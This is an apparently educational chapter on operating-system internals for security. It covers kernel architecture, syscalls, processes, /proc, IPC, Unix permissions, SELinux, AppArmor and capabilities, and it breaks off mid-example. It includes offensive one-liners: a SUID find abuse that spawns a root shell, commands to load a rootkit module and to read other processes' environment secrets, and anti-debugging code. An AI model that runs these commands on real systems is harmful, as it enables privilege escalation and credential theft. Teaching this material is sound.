# Chapter 2: Operating System Fundamentals for Security

> **Masterclass Note:** This chapter is the foundation of everything that follows. Whether you are attacking systems or defending them, OS internals are the battlefield. You cannot exploit what you do not understand. You cannot defend what you cannot see. Every privilege escalation, every credential theft, every container escape — they all come down to the concepts in this chapter.

---

## 2.1 Why OS Knowledge is Critical for Security

### Kernel Space vs User Space — The Most Important Security Boundary

Every modern operating system draws a hard line between two worlds: **kernel space** and **user space**. This boundary is enforced by the CPU hardware itself, not just by software. Understanding it is the single most important concept in offensive and defensive security.

**User space** is where your programs live. Your web browser, your word processor, your malware — they all run in user space. Code executing here has limited privileges. It cannot directly access hardware. It cannot read another process's memory. It cannot modify the kernel. When user-space code tries to do something it is not allowed to do, the CPU raises an exception and the kernel handles it, usually by killing the offending process.

**Kernel space** is where the operating system lives. The kernel has unrestricted access to everything: hardware, memory, all processes, all files, all network interfaces. Code running in kernel space runs with the highest possible privilege. There is no software mechanism above it to check its actions. If you control kernel space, you control the machine — completely and absolutely.

The boundary between these two worlds is enforced by the CPU's privilege rings (discussed in section 2.2). The key insight is this: **the boundary exists to protect the kernel from user-space code**. Everything the kernel does to protect users from each other — memory isolation, file permissions, capability checks — can be bypassed if you find a way to execute code in kernel space.

```
+--------------------------------------------------+
|              USER SPACE                          |
|   [Browser]  [SSH daemon]  [Web server]          |
|   [Malware]  [Shell]       [Your program]        |
|                                                  |
|    Limited privileges. Cannot touch hardware.    |
|    Cannot read other processes' memory.          |
+--------------------------------------------------+
         |              ^
         | syscall      | return
         v              |
+--------------------------------------------------+
|              KERNEL SPACE                        |
|   Process scheduler, Memory manager,            |
|   File systems, Network stack, Device drivers   |
|                                                  |
|   UNRESTRICTED. Owns everything.                 |
|   No higher authority checks its actions.        |
+--------------------------------------------------+
         |
         v
     [ HARDWARE: CPU, RAM, Disks, Network cards ]
```

### Why Every Privilege Escalation Eventually Touches the Kernel

When an attacker escalates privileges, they are ultimately trying to get the kernel to believe they have more permissions than they actually do. Every privilege escalation technique either:

1. **Exploits the kernel directly** — using a kernel vulnerability to execute code in kernel space (CVE-2021-4034 PwnKit, Dirty COW, etc.)
2. **Tricks a privileged process** — convincing a process that runs as root or SYSTEM to do something on the attacker's behalf (SUID exploitation, DLL hijacking, service misconfigurations)
3. **Steals credentials** — obtaining the credentials of a higher-privileged user and authenticating as them legitimately

In cases 2 and 3, the attacker is still ultimately getting the kernel to grant them elevated privileges — they have just found an indirect path. The kernel is the gatekeeper. Every path to full system control passes through it.

### How Attackers Move From "I Have a Web Shell" to "I Own the System"

Let us trace a realistic attack path. A web application vulnerability gives an attacker the ability to execute commands as `www-data` (a low-privileged web server user). Here is how they escalate:

**Step 1 — Reconnaissance:** The attacker reads `/proc/self/status` to understand their current privileges, runs `id` and `whoami`, checks `sudo -l` for allowed commands, searches for SUID binaries with `find / -perm -4000 2>/dev/null`, and looks for misconfigured services.

**Step 2 — Local Privilege Escalation:** They find a vulnerable SUID binary, or a world-writable cron job running as root, or an unpatched kernel. They exploit it. Now they have a shell running as root.

**Step 3 — Persistence:** Root access lets them install a kernel module (rootkit), add SSH keys, create new user accounts, modify PAM to accept any password, or install a cron job.

**Step 4 — Lateral Movement:** With root on one machine, they read `/etc/shadow` for password hashes, dump SSH private keys from home directories, access application secrets from config files, and use those credentials to pivot to other machines.

The entire path from web shell to domain compromise is paved with OS-level primitives: file permissions, SUID bits, kernel syscalls, process privileges. This is why OS knowledge is not optional for security professionals.

---

## 2.2 Kernel Architecture

### Monolithic Kernel (Linux)

In a monolithic kernel, the entire operating system — the scheduler, memory manager, file system drivers, network stack, device drivers — runs in a single large program in kernel space.

**Advantages:**
- Fast. Function calls within the kernel are just jumps. No context switching between components.
- Mature. Linux has decades of optimization.

**Security disadvantages:**
- Huge attack surface. Every device driver, every file system, every protocol implementation runs in ring 0. A bug in an obscure WiFi driver can give an attacker kernel code execution.
- A compromised kernel component compromises everything.
- Modern mitigations (SMEP, SMAP, KASLR) help but do not eliminate the fundamental problem.

Linux uses a monolithic kernel with loadable kernel modules (LKMs) for extensibility. The kernel itself is compiled as a single binary (`vmlinuz`), and modules can be loaded and unloaded at runtime.

### Microkernel (L4, Minix, QNX)

In a microkernel architecture, the kernel itself is kept as small as possible. Only the absolute minimum runs in kernel space: basic scheduling, inter-process communication (IPC), and memory management. Everything else — file systems, device drivers, network stacks — runs as user-space processes.

**Security advantages:**
- Dramatically smaller attack surface in the kernel itself.
- A bug in a file system driver crashes that driver's user-space process, not the whole kernel.
- Mandatory isolation between components by design.

**Disadvantages:**
- Slower due to context switching overhead for IPC between components.
- More complex to implement correctly.
- The security advantage requires that the IPC mechanism itself is correct — bugs there are catastrophic.

Minix is famous for being used as the inspiration for Linux. L4 is used in security-critical embedded systems. The seL4 microkernel has been formally verified to be correct with mathematical proof.

### Hybrid Kernel (Windows NT)

Windows uses what Microsoft calls a hybrid kernel. In theory it borrows from both monolithic and microkernel designs. In practice, Windows NT's kernel (`ntoskrnl.exe`) runs substantial functionality in kernel mode, including the graphics subsystem (moved to kernel in Windows NT 4.0 for performance reasons), which greatly increased the attack surface.

The Windows kernel architecture includes:
- **HAL (Hardware Abstraction Layer):** abstracts hardware differences
- **Kernel:** basic OS services, scheduling
- **Executive:** I/O manager, object manager, security reference monitor, process manager, memory manager
- **Device drivers:** loaded into kernel space

From a security perspective, Windows kernel mode is vast. The attack surface is comparable to Linux despite the "hybrid" label.

### Kernel Modules — The Ultimate Backdoor

Linux kernel modules (LKMs) are object files that can be loaded into the running kernel with `insmod` or `modprobe`. They run in ring 0 with full kernel privileges.

A malicious kernel module — a kernel rootkit — is the most powerful form of malware:

- It can **hide files** by hooking the `getdents64` syscall and filtering its results
- It can **hide processes** by removing entries from the kernel's process list
- It can **hide network connections** by hooking `/proc/net/tcp`
- It can **intercept keystrokes** before they reach any user-space process
- It can **bypass all user-space security tools** — antivirus, EDR agents, auditd — because it runs beneath them
- It can **persist across reboots** by adding itself to module load lists

The implication: once a kernel rootkit is installed, **you cannot trust anything the kernel tells you**. `ls` shows you what the kernel's VFS layer says is there. If the kernel is lying, `ls` is lying. This is why incident response on a potentially rootkitted machine requires booting from external media and analyzing the disk offline.

Loading a module requires root privileges (CAP_SYS_MODULE). But once you have root, loading a rootkit is trivial:

```bash
# Compile and load a kernel module (requires root)
insmod my_rootkit.ko

# Or with modprobe (uses module path resolution)
modprobe my_rootkit

# Check loaded modules (a rootkit will hide itself from this)
lsmod
cat /proc/modules
```

### The Ring Model

Modern x86-64 CPUs implement a privilege model called **protection rings**. There are four rings (0 through 3), though in practice only two are used by mainstream operating systems.

```
        +----------------------------------+
        |  Ring 0 — Kernel Mode           |
        |  Full hardware access           |
        |  All instructions permitted     |
        |  Kernel, device drivers         |
        |  +--------------------------+   |
        |  |  Ring 1 — (unused)      |   |
        |  |  Originally for OS       |   |
        |  |  services. Rarely used.  |   |
        |  |  +--------------------+  |   |
        |  |  | Ring 2 — (unused)  |  |   |
        |  |  | Originally for     |  |   |
        |  |  | device drivers.    |  |   |
        |  |  | Rarely used.       |  |   |
        |  |  | +--------------+   |  |   |
        |  |  | | Ring 3       |   |  |   |
        |  |  | | User Mode    |   |  |   |
        |  |  | | Applications |   |  |   |
        |  |  | | Most limited |   |  |   |
        |  |  | +--------------+   |  |   |
        |  |  +--------------------+  |   |
        |  +--------------------------+   |
        +----------------------------------+
```

The current privilege level (CPL) is stored in the bottom two bits of the CS (code segment) register. Ring 0 = CPL 0. Ring 3 = CPL 3.

When user-space code (CPL 3) tries to execute a privileged instruction, the CPU raises a General Protection Fault (#GP). The kernel handles this exception and typically kills the process.

**Hypervisors** introduced Ring -1 (VMX root mode on Intel). A hypervisor runs beneath the OS, controlling the physical machine while the OS believes it has direct hardware access. This is how virtual machines work and also how some rootkits operate.

**UEFI firmware** operates at an even lower level, running before the OS boots. Firmware rootkits (like the NSA's DEITYBOUNCE) persist even across OS reinstalls because they live in the firmware flash memory.

---

## 2.3 System Calls — The Bridge Between User and Kernel

### What a Syscall Is

A **system call** (syscall) is the ONLY legitimate mechanism for user-space code to request services from the kernel. When your program wants to read a file, create a process, allocate memory, send network data, or do virtually anything that involves the OS, it must make a syscall.

This is the enforcement point for the user/kernel boundary. The kernel validates every syscall: Does this process have permission? Is this a valid memory address? Does this file exist? The syscall is where security policy is enforced.

If user-space code could directly access kernel memory or hardware, the entire security model would collapse. The syscall interface is what makes that impossible — legitimate code must ask the kernel, and the kernel decides.

### How Syscalls Work on x86-64

On x86-64 Linux, the `SYSCALL` instruction transfers execution from ring 3 to ring 0 via a mechanism called the **syscall MSR** (Model Specific Register). The CPU saves the current instruction pointer and stack, switches to the kernel stack, and jumps to the syscall handler.

The calling convention for x86-64 Linux syscalls:

```
Register  | Purpose
----------|------------------------------------------
RAX       | Syscall number (which syscall to invoke)
RDI       | First argument
RSI       | Second argument
RDX       | Third argument
R10       | Fourth argument (note: not RCX like in C ABI)
R8        | Fifth argument
R9        | Sixth argument
RAX       | Return value (after syscall completes)
```

Example: calling `write(1, "hello\n", 6)` in assembly:

```asm
; write(fd=1, buf=message, count=6)
mov rax, 1          ; syscall number for write
mov rdi, 1          ; fd = 1 (stdout)
lea rsi, [message]  ; pointer to buffer
mov rdx, 6          ; number of bytes
syscall             ; transfer to kernel

; After syscall returns, RAX holds bytes written (or negative errno)
```

The full syscall table for Linux x86-64 is at `/usr/include/asm/unistd_64.h` or online at syscalls.kernelgrok.com.

### Important Syscalls for Security Researchers

Understanding these syscalls is essential for malware analysis, exploit development, and building security tools:

**File Operations:**
```
open(pathname, flags, mode)    - syscall 2  - open or create a file
read(fd, buf, count)           - syscall 0  - read from file descriptor
write(fd, buf, count)          - syscall 1  - write to file descriptor
close(fd)                      - syscall 3  - close file descriptor
openat(dirfd, pathname, flags) - syscall 257 - open relative to directory fd
```

**Process Execution:**
```
execve(filename, argv, envp)   - syscall 59  - replace process image with new program
                                              - THIS IS HOW MALWARE LAUNCHES PAYLOADS
execveat(dirfd, pathname, ...) - syscall 322 - execve with directory fd
```

**Memory Management:**
```
mmap(addr, len, prot, flags, fd, off) - syscall 9  - map files or anonymous memory
mprotect(addr, len, prot)             - syscall 10 - change memory protection flags
                                                    - CRITICAL: used by shellcode to make
                                                    - memory executable (PROT_EXEC)
munmap(addr, len)                     - syscall 11 - unmap memory
brk(addr)                             - syscall 12 - change heap end
```

**Process Creation:**
```
fork()              - syscall 57  - create child process (copy of parent)
clone(fn, stack, flags, arg, ...) - syscall 56 - flexible process/thread creation
                                               - used by containers for namespaces
wait4(pid, status, options, rusage) - syscall 61 - wait for child to change state
```

**Debugging/Tracing:**
```
ptrace(request, pid, addr, data) - syscall 101 - trace/control another process
                                               - used by gdb, strace, debuggers
                                               - used by malware to detect debuggers
                                               - used by sandbox evasion
```

**Networking:**
```
socket(domain, type, protocol) - syscall 41 - create socket
connect(sockfd, addr, addrlen) - syscall 42 - connect to remote address
bind(sockfd, addr, addrlen)    - syscall 49 - bind socket to local address
listen(sockfd, backlog)        - syscall 50 - mark socket as passive
accept(sockfd, addr, addrlen)  - syscall 43 - accept incoming connection
sendto / recvfrom              - syscall 44/45 - send/receive data
```

**Signal Delivery:**
```
kill(pid, sig) - syscall 62 - send signal to process
                            - used by malware for inter-process communication
                            - used to detect sandbox environments
```

### How seccomp Restricts Syscalls

**seccomp** (secure computing mode) allows a process to install a filter that restricts which syscalls it can make. This is a kernel-enforced allowlist.

There are two modes:
- **SECCOMP_MODE_STRICT:** Only allows `read`, `write`, `_exit`, and `sigreturn`. Extremely restrictive.
- **SECCOMP_MODE_FILTER:** Uses BPF (Berkeley Packet Filter) programs to inspect syscall numbers and arguments. Much more flexible.

With seccomp-BPF, you can say: "This process is allowed to call `read` and `write`, but only if the file descriptor is less than 5. It cannot call `execve` at all. It cannot call `socket`. If it tries, kill it with SIGSYS."

```c
// Simplified seccomp filter example using libseccomp
scmp_filter_ctx ctx = seccomp_init(SCMP_ACT_KILL); // default: kill
seccomp_rule_add(ctx, SCMP_ACT_ALLOW, SCMP_SYS(read), 0);
seccomp_rule_add(ctx, SCMP_ACT_ALLOW, SCMP_SYS(write), 0);
seccomp_rule_add(ctx, SCMP_ACT_ALLOW, SCMP_SYS(exit_group), 0);
seccomp_load(ctx);
// Now if this process calls execve, it dies with SIGSYS
```

Used by: Chrome (each tab/renderer is seccomp-filtered), Docker containers, systemd services, OpenSSH, many security-conscious applications.

Check if a process has seccomp active:
```bash
cat /proc/[pid]/status | grep Seccomp
# Seccomp: 0 = disabled, 1 = strict, 2 = filter
```

### strace for Malware Analysis

`strace` works by using `ptrace` to intercept every syscall a process makes. This is invaluable for malware analysis:

```bash
# Trace all syscalls of a running program
strace -p 1234

# Trace a new process and all its children
strace -f -p 1234

# Record timestamps and time spent in each syscall
strace -tt -T ./malware_sample

# Only trace specific syscalls
strace -e trace=openat,execve,connect ./suspicious_binary

# Save output to file
strace -o /tmp/trace.log ./suspicious_binary

# Count syscall frequency
strace -c ./suspicious_binary
```

What to look for when analyzing malware with strace:
- `openat` calls to read `/etc/passwd`, `/etc/shadow`, SSH keys
- `connect` calls to suspicious IP addresses
- `execve` calls launching other processes
- `mprotect` calls making memory executable (shellcode injection)
- `ptrace` calls (anti-debugging, or injecting into other processes)
- `socket` calls followed by `connect` (C2 communication)

---

## 2.4 Processes and Threads Deep Dive

### What Is a Process?

A **process** is the OS abstraction for a running program. It is not just the code — a process is a complete isolated execution environment consisting of:

- **Virtual address space:** A private mapping of virtual memory addresses. The process believes it has the entire address space to itself (typically 128TB on x86-64 Linux). The kernel maintains page tables that translate virtual addresses to physical memory addresses.
- **File descriptor table:** The set of open files, sockets, pipes, and devices the process has handles to.
- **Signal handlers:** Functions to call when signals are delivered.
- **Security context:** The user ID (UID), group ID (GID), supplementary groups, capabilities, and SELinux/AppArmor label the process runs under. THIS IS THE SECURITY-RELEVANT PART.
- **Resource limits:** Maximum CPU time, maximum memory, maximum file descriptors (set via `ulimit` / `setrlimit`).

Two processes with different UIDs cannot access each other's memory. The kernel enforces this using the page tables — process A's page table does not contain mappings to process B's physical memory pages.

### Threads vs Processes

A **thread** is like a lightweight process. Multiple threads within the same process share:
- The same virtual address space (they can read/write the same memory)
- The same file descriptor table
- The same signal handlers
- The same security context (UID, GID, capabilities)

Each thread has its own:
- Stack
- Registers (including instruction pointer)
- Thread-local storage

Security implication: **threads within a process are not isolated from each other**. A bug in one thread can corrupt another thread's stack. Race conditions between threads can create vulnerabilities (TOCTOU — Time of Check, Time of Use). Dirty COW (CVE-2016-5195) was a race condition in the kernel's copy-on-write mechanism exploitable via threads.

### fork() and exec()

Understanding `fork()` and `exec()` is essential for understanding how processes work and how malware spawns payloads.

**fork()** creates an exact copy of the calling process. Both the parent and child continue executing from the point of the fork. The return value distinguishes them: 0 in the child, the child's PID in the parent.

```c
pid_t pid = fork();
if (pid == 0) {
    // Child process: this is the copy
    // Runs as the same user as parent
    // Has copies of all open file descriptors
    // Has same memory content (copy-on-write)
} else {
    // Parent process
    // pid holds child's PID
}
```

**exec()** family of functions replace the current process image with a new program. The process keeps the same PID, but its memory is wiped and replaced with the new program's code and data. File descriptors marked as `O_CLOEXEC` are closed.

Security relevance: When a SUID program is executed, `execve()` notices the SUID bit and sets the effective UID to the file owner's UID. This is the fundamental mechanism of SUID exploitation.

```bash
# Classic fork+exec pattern in shell:
/bin/bash -c "id"
# shell forks, child calls exec("/bin/bash", ["-c", "id"])
```

### Process Identifiers

```
PID  - Process ID: unique identifier for this process
PPID - Parent PID: PID of the process that created this one
PGID - Process Group ID: used for job control in shells (Ctrl+C kills the group)
SID  - Session ID: used for terminal association
```

Security relevance:
- Unusual PPID relationships can indicate process injection. If `svchost.exe` has a parent that is not `services.exe`, that is suspicious.
- Attackers often try to re-parent their processes (using techniques like `CreateProcess` with `UpdateProcThreadAttribute` on Windows) to look like legitimate processes.

```bash
# View process tree with relationship information
ps axjf
# or
pstree -p

# Show PID, PPID, command for all processes
ps -eo pid,ppid,cmd
```

### Zombie Processes

When a process exits, it does not immediately disappear. It becomes a **zombie** — a process that has finished but whose exit status has not yet been collected by its parent. The zombie holds a PID slot and an entry in the process table.

A parent collects the exit status with `wait()` or `waitpid()`, which destroys the zombie. If the parent exits without calling `wait()`, the zombie is adopted by `init` (PID 1), which periodically reaps zombies.

Security relevance: A large number of zombie processes can indicate a buggy application that is not properly managing child processes. In some extreme cases, zombie accumulation can exhaust PID space, causing a denial of service.

### The /proc Filesystem

On Linux, `/proc` is a virtual filesystem that provides a window into the kernel's internal state. It is one of the most valuable resources for both attackers and defenders.

```
/proc/[pid]/              - directory for each process
/proc/[pid]/cmdline       - command line that started the process (null-separated)
/proc/[pid]/environ       - environment variables (null-separated, readable by process owner)
/proc/[pid]/exe           - symlink to the executable binary
/proc/[pid]/fd/           - directory of open file descriptors (symlinks to actual files)
/proc/[pid]/maps          - virtual memory map (address ranges, permissions, mapped files)
/proc/[pid]/mem           - process memory (can be read/written by ptrace-capable processes)
/proc/[pid]/status        - process status: UIDs, GIDs, capabilities, seccomp status
/proc/[pid]/net/tcp       - network connections (same as netstat output)
/proc/self/               - points to current process's /proc entry
```

**Attacker use of /proc:**
```bash
# Read environment variables of another process (if readable)
cat /proc/1234/environ | tr '\0' '\n'
# Often contains: DATABASE_PASSWORD=..., AWS_SECRET_ACCESS_KEY=..., etc.

# See what files a process has open
ls -la /proc/1234/fd/

# Read the executable even if the file was deleted from disk
cat /proc/1234/exe > /tmp/recovered_binary

# Get memory map to understand binary layout (useful for ASLR bypass)
cat /proc/1234/maps

# Check capabilities
cat /proc/1234/status | grep Cap
```

**Defender use of /proc:**
```bash
# Find processes hiding their cmdline (malware often does this)
for pid in /proc/[0-9]*/; do
    cmd=$(cat "$pid/cmdline" 2>/dev/null | tr '\0' ' ')
    echo "PID: $(basename $pid) CMD: $cmd"
done

# Find deleted executables still running (malware trick: delete yourself after launch)
ls -la /proc/*/exe 2>/dev/null | grep deleted
```

---

## 2.5 Inter-Process Communication (IPC)

### IPC Mechanisms

Processes are isolated from each other by design, but they often need to communicate. The OS provides several IPC mechanisms, each with different security properties.

**Anonymous Pipes:**
```bash
# | is a pipe in shell
ls -la | grep ".conf"
# Creates two processes; stdout of ls becomes stdin of grep
# Kernel buffer between them; unidirectional
# Cannot be shared between unrelated processes (no name)
```

Security note: Pipes can leak sensitive data. A classic mistake is piping passwords as command arguments.

**Named Pipes (FIFOs):**
```bash
# Create a named pipe
mkfifo /tmp/my_pipe

# Process 1: write to it
echo "secret" > /tmp/my_pipe

# Process 2: read from it
cat /tmp/my_pipe
```

Named pipes have filesystem permissions. They can be used by unrelated processes. Malware sometimes uses named pipes for C2 communication between a dropper and its payload.

**Unix Domain Sockets:**
Faster than TCP loopback. Used by Docker daemon (`/var/run/docker.sock`), D-Bus, systemd. The socket file has filesystem permissions. Access to `/var/run/docker.sock` is equivalent to root — you can use it to escape containers.

```bash
# List unix domain sockets
ss -xl
netstat -lx

# The infamous docker socket escape:
# If you can access /var/run/docker.sock from inside a container,
# you can mount the host filesystem and escape
```

**Shared Memory:**
```bash
# The fastest IPC — processes map the same physical pages
# System V shared memory segments visible with:
ipcs -m

# POSIX shared memory appears in /dev/shm/
ls /dev/shm/
```

Security note: Shared memory attacks — if two processes share memory, a race condition can allow one to corrupt the other's data. Also, sensitive data left in `/dev/shm` may be readable by other processes with appropriate permissions.

**Message Queues:**
Kernel-managed queues. Each message has a type. Processes can selectively receive messages by type.

```bash
# System V message queues
ipcs -q
```

### Signals

Signals are asynchronous notifications sent to a process. They interrupt normal execution and invoke a signal handler (or perform a default action).

```
Signal      | Number | Default Action | Notes
------------|--------|----------------|--------------------------------
SIGTERM     | 15     | Terminate      | Graceful shutdown. Can be caught.
SIGKILL     | 9      | Terminate      | CANNOT BE CAUGHT OR IGNORED.
                                       | Kernel forcibly kills the process.
SIGSEGV     | 11     | Core dump      | Segmentation fault. Invalid memory access.
                                       | Often indicates a bug or exploitation attempt.
SIGINT      | 2      | Terminate      | Ctrl+C from terminal. Can be caught.
SIGTRAP     | 5      | Core dump      | Used by debuggers. int3 instruction.
SIGSTOP     | 19     | Stop           | CANNOT BE CAUGHT. Pause process.
SIGCONT     | 18     | Continue       | Resume stopped process.
SIGUSR1/2   | 10/12  | Terminate      | User-defined. Applications use for reload, etc.
```

**SIGKILL cannot be caught, blocked, or ignored.** This is the kernel's override mechanism. When you need to kill a process that is ignoring SIGTERM, you send SIGKILL and the kernel handles termination directly, not via the process.

**Malware using SIGTRAP to detect debuggers:**
```c
// Anti-debugging technique using signals
#include <signal.h>

int being_debugged = 1; // Start assuming debugger

void sigtrap_handler(int sig) {
    being_debugged = 0; // If we handle it, no debugger intercepted it
}

void check_debugger() {
    signal(SIGTRAP, sigtrap_handler);
    raise(SIGTRAP); // Send ourselves SIGTRAP
    // If a debugger is attached, IT intercepts the signal and we never reach the handler
    // Our handler never runs, being_debugged stays 1
    if (being_debugged) {
        exit(0); // Detected debugger, bail out
    }
}
```

Other signal-based anti-debugging: checking if `ptrace(PTRACE_TRACEME, 0, 0, 0)` returns -1 (a process can only be traced by one tracer; if already traced by a debugger, this fails).

---

## 2.6 Linux File Permissions and Special Bits

### Standard Unix Permissions

Every file and directory has three sets of permissions: **owner**, **group**, and **other** (everyone else). Each set has three bits: **read (r)**, **write (w)**, and **execute (x)**.

```bash
# Output of ls -la:
-rwxr-xr-- 1 alice developers 4096 Jun 10 12:00 script.sh
# ^ type    ^ owner perms
#  ^^^       ^^^ group perms
#     ^^^       ^^^ other perms
```

Interpretation of `rwxr-xr--`:
- Owner (alice): rwx — can read, write, and execute
- Group (developers): r-x — can read and execute, cannot write
- Other (everyone else): r-- — can only read

### Numeric (Octal) Notation

```
r = 4
w = 2
x = 1

rwx = 4+2+1 = 7
rw- = 4+2+0 = 6
r-x = 4+0+1 = 5
r-- = 4+0+0 = 4

chmod 755 file   = rwxr-xr-x
chmod 644 file   = rw-r--r--
chmod 600 file   = rw-------
chmod 777 file   = rwxrwxrwx (dangerous for executables)
```

### umask

The **umask** (user file creation mask) specifies which permission bits are REMOVED by default when creating new files.

```bash
umask          # Show current umask
umask 022      # Common setting: removes write from group and other

# With umask 022:
# New file:      666 - 022 = 644 (rw-r--r--)
# New directory: 777 - 022 = 755 (rwxr-xr-x)

# With umask 077 (paranoid):
# New file:      666 - 077 = 600 (rw-------)
# New directory: 777 - 077 = 700 (rwx------)
```

### SUID Bit — The Most Important Special Bit for Security

The **Set User ID (SUID)** bit causes an executable, when run, to execute with the **file owner's UID** rather than the running user's UID.

**The canonical example: passwd**

The `passwd` command allows any user to change their own password. Passwords are stored in `/etc/shadow`, which is owned by root and not readable or writable by normal users. Yet `passwd` must write to `/etc/shadow`. The solution: `passwd` is owned by root and has the SUID bit set. When any user runs `passwd`, the process runs as root, not as that user.

```bash
ls -la /usr/bin/passwd
# -rwsr-xr-x 1 root root 68208 Mar 14 2024 /usr/bin/passwd
#    ^
#    The 's' in the owner execute position = SUID bit + execute
#    If it were 'S' (capital), SUID is set but execute is NOT set (usually a mistake)
```

**Why SUID is a security risk:**

If a SUID root binary has a vulnerability (buffer overflow, command injection, path traversal), exploiting it gives the attacker a root process. The binary runs as root; if you can control its execution, you are root.

**Finding SUID binaries (essential recon step):**
```bash
# Find all SUID binaries on the system
find / -perm -4000 -type f 2>/dev/null

# Find SUID AND SGID
find / -perm /6000 -type f 2>/dev/null

# Find SUID binaries and show owner
find / -perm -4000 -type f -exec ls -la {} \; 2>/dev/null
```

GTFOBins (gtfobins.github.io) documents how to abuse SUID binaries like `find`, `vim`, `python`, `bash`, `cp`, `nmap` for privilege escalation.

Example abuse — if `/usr/bin/find` has SUID root:
```bash
find . -exec /bin/sh -p \; -quit
# -p flag preserves effective UID (root)
# You now have a root shell
```

### SGID Bit

The **Set Group ID (SGID)** bit works like SUID but for the group. An SGID executable runs with the file's group GID, not the user's GID.

On directories, SGID means new files created inside inherit the directory's group rather than the creator's primary group. Useful for shared project directories.

```bash
# Find SGID files
find / -perm -2000 -type f 2>/dev/null
```

### Sticky Bit

The **sticky bit** on a directory means that only the file owner, the directory owner, or root can delete or rename files within it. Other users with write permission on the directory cannot delete files they do not own.

```bash
ls -la /tmp
# drwxrwxrwt  ... /tmp
#          ^
#          't' = sticky bit + execute, 'T' = sticky bit without execute
```

The classic use is `/tmp`: everyone can create files there, but no one can delete someone else's files.

### Filesystem ACLs

Standard Unix permissions only support one owner, one group, and other. **Access Control Lists (ACLs)** allow fine-grained permissions for arbitrary users and groups.

```bash
# View ACLs on a file
getfacl /path/to/file

# Output example:
# # file: /path/to/file
# # owner: alice
# # group: developers
# user::rw-              <- owner permissions
# user:bob:r--           <- specific user bob can read
# user:charlie:rwx       <- specific user charlie has full access
# group::r--             <- group permissions
# mask::rwx              <- effective rights mask
# other::---             <- others have no access

# Set ACL to give user bob read access
setfacl -m u:bob:r /path/to/file

# Set ACL to give group ops write access
setfacl -m g:ops:rw /path/to/file

# Remove all ACLs
setfacl -b /path/to/file
```

ACLs are commonly overlooked in security assessments. A file might appear to have `---` for "other" in standard permissions but still be readable via an ACL entry. Always check both.

---

## 2.7 Linux Security Mechanisms — The Defense Stack

### SELinux

**SELinux (Security-Enhanced Linux)** is a **Mandatory Access Control (MAC)** system originally developed by the NSA. Unlike Discretionary Access Control (DAC — standard Unix permissions), MAC means access decisions are made by policy, not by file owners. Even the root user cannot bypass SELinux policy.

**How SELinux Works:**

Every subject (process) and object (file, socket, etc.) has a **security context**, also called a label:
```
user:role:type:level
```

Example: `unconfined_u:unconfined_r:unconfined_t:s0` (a regular user's shell)
Example: `system_u:system_r:httpd_t:s0` (Apache web server process)
Example: `system_u:object_r:httpd_sys_content_t:s0` (a file Apache is allowed to read)

SELinux policy defines which types can access which other types and in what ways. The Apache process running as type `httpd_t` can read files labeled `httpd_sys_content_t` but cannot read files labeled `shadow_t` (password hashes) — even if the file permissions would otherwise allow it.

**How It Stops Privilege Escalation:**

If an attacker exploits Apache and gets code execution as `www-data`, they are still confined to the `httpd_t` SELinux domain. They cannot:
- Write to `/etc/passwd` or `/etc/shadow` (wrong label)
- Access other users' home directories
- Modify system binaries
- Open network connections not permitted by httpd_t policy

The SELinux policy is an independent, kernel-enforced layer. Bypassing it requires either a kernel vulnerability or a policy that is too permissive.

**SELinux Modes:**
```bash
# Enforcing: policy violations are denied AND logged
# Permissive: policy violations are ONLY LOGGED (not denied) — used for debugging policy
# Disabled: SELinux is not active

# Check current mode
getenforce
sestatus

# Temporarily switch to permissive (survives until reboot)
setenforce 0   # permissive
setenforce 1   # enforcing

# Permanent mode is in /etc/selinux/config
cat /etc/selinux/config
```

**Real Example — Apache Directory Restriction:**
```bash
# Create a directory Apache should NOT access
mkdir /secret-data
echo "classified" > /secret-data/secret.txt
chown apache:apache /secret-data/secret.txt
chmod 644 /secret-data/secret.txt

# DAC check: apache user owns the file, can read it
# SELinux check: /secret-data has no httpd_sys_content_t label
# Result: SELinux DENIES access even though DAC would allow it

# You'd see in /var/log/audit/audit.log:
# type=AVC msg=audit(1234.567:890): avc: denied { read } for pid=1234
# comm="httpd" name="secret.txt" scontext=system_u:system_r:httpd_t:s0
# tcontext=unconfined_u:object_r:default_t:s0 tclass=file permissive=0
```

### AppArmor

**AppArmor** is an alternative MAC system used primarily in Ubuntu and Debian. Rather than labeling individual files, AppArmor works with **profiles** that specify what each program is allowed to do.

AppArmor profiles are stored in `/etc/apparmor.d/` and specify:
- Which files the program can read, write, or execute
- Which capabilities it can use
- Which network operations it can perform
- Which other programs it can execute

```
# Example AppArmor profile snippet for nginx
/usr/sbin/nginx {
  capability net_bind_service,  # Can bind to ports < 1024
  
  /var/log/nginx/** rw,         # Can read/write its own logs
  /etc/nginx/** r,              # Can read its config
  /var/www/html/** r,           # Can read web content
  
  deny /etc/shadow r,           # Explicitly cannot read shadow file
  deny /home/** r,              # Cannot access user home dirs
}
```

**Modes:**
- **enforce:** Profile is active; violations are denied and logged
- **complain:** Violations are logged but not denied (for developing profiles)

```bash
# Check AppArmor status
aa-status

# See which profiles are in enforce vs complain mode
aa-status | grep -A5 "profiles are in enforce"

# Put a profile in enforce mode
aa-enforce /etc/apparmor.d/usr.sbin.nginx

# Put a profile in complain mode (for testing)
aa-complain /etc/apparmor.d/usr.sbin.nginx
```

**SELinux vs AppArmor:** SELinux is more powerful and fine-grained but significantly more complex to configure. AppArmor is easier to write profiles for but based on path (which can be tricky with symlinks) rather than inode labels. In practice, Red Hat/CentOS/Fedora use SELinux; Ubuntu/Debian use AppArmor.

### Linux Capabilities

Traditionally, Unix had a binary model: either you are root (can do everything) or you are not root (severely limited). **Capabilities** break root's power into ~40 distinct privileges that can be granted independently.

**Key capabilities and their security implications:**

```
CAP_NET_BIND_SERVICE  - Bind to ports below 1024 (HTTP, HTTPS, SSH)
                        Exploit: a process with this can impersonate system services

CAP_NET_RAW           - Use raw sockets (ping, packet sniffing, ARP spoofing)
                        Exploit: network sniffing from a container

CAP_SYS_PTRACE        - Use ptrace on any process (debug, inject)
                        Exploit: inject code into other processes, credential theft from memory

CAP_DAC_OVERRIDE      - Bypass file read/write/execute permission checks
                        Exploit: read /etc/shadow, overwrite system files

CAP_SYS_ADMIN         - The "kitchen sink" capability — equivalent to root in many ways
                        Exploit: mount filesystems, change namespaces, load kernel modules

CAP_SETUID            - Arbitrarily change UID (become any user)
                        Exploit: become root (setuid(0))

CAP_NET_ADMIN         - Network administration (interfaces, routes, firewalls)
                        Exploit: modify iptables rules, remove firewall rules

CAP_SYS_MODULE        - Load and unload kernel modules
                        Exploit: load a rootkit — game over
```

**Checking capabilities:**
```bash
# Check capabilities of a file (executable)
getcap /usr/bin/ping
